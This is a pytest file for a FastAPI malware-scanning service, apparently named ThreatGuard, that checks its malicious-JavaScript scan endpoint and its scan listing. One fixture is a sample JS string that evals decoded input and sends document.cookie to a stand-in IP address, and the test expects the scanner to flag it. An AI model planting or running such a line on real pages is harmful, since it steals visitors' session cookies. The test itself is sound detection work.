"""Tests for malicious JS scan endpoint (MVP)."""

from fastapi.testclient import TestClient

from app.core.config import get_settings
from app.db.session import init_db
from app.main import create_app


def _auth_headers() -> dict[str, str]:
    token = (get_settings().threatguard_local_token or "").strip()
    return {"X-ThreatGuard-Token": token} if token else {}


def test_scan_malicious_js_benign() -> None:
    init_db()
    with TestClient(create_app()) as client:
        resp = client.post(
            "/api/v1/scans/malicious-js",
            headers=_auth_headers(),
            json={"source_code": "function add(a,b){ return a+b; } console.log(add(1,2));"},
        )
        assert resp.status_code == 200
        body = resp.json()
        assert body["scan_type"] == "malicious_js"
        assert body["verdict"] in {"Benign", "Unknown", "Malicious"}
        assert body["risk_score"] >= 0
        assert "reasons" in body and isinstance(body["reasons"], list)
        assert body["snippet_stored"] is False


def test_scan_malicious_js_suspicious() -> None:
    init_db()
    with TestClient(create_app()) as client:
        payload = {
            "source_code": "var p = atob('Zm9v'); eval(p); fetch('http://203.0.113.10/x?c='+document.cookie);",
            "filename": "sample.js",
        }
        resp = client.post("/api/v1/scans/malicious-js", headers=_auth_headers(), json=payload)
        assert resp.status_code == 200
        body = resp.json()
        assert body["verdict"] in {"Malicious", "Unknown"}
        assert body["risk_score"] >= 25
        rules = {r["rule"] for r in body["reasons"]}
        assert "JS_EVAL" in rules or "JS_DECODE" in rules


def test_scan_list_and_get() -> None:
    init_db()
    with TestClient(create_app()) as client:
        create = client.post("/api/v1/scans/malicious-js", headers=_auth_headers(), json={"source_code": "console.log('ok');"})
        assert create.status_code == 200
        scan_id = create.json()["id"]

        listing = client.get("/api/v1/scans?limit=10", headers=_auth_headers())
        assert listing.status_code == 200
        data = listing.json()
        assert data["total"] >= 1
        assert any(item["id"] == scan_id for item in data["items"])

        detail = client.get(f"/api/v1/scans/{scan_id}", headers=_auth_headers())
        assert detail.status_code == 200
        assert detail.json()["id"] == scan_id
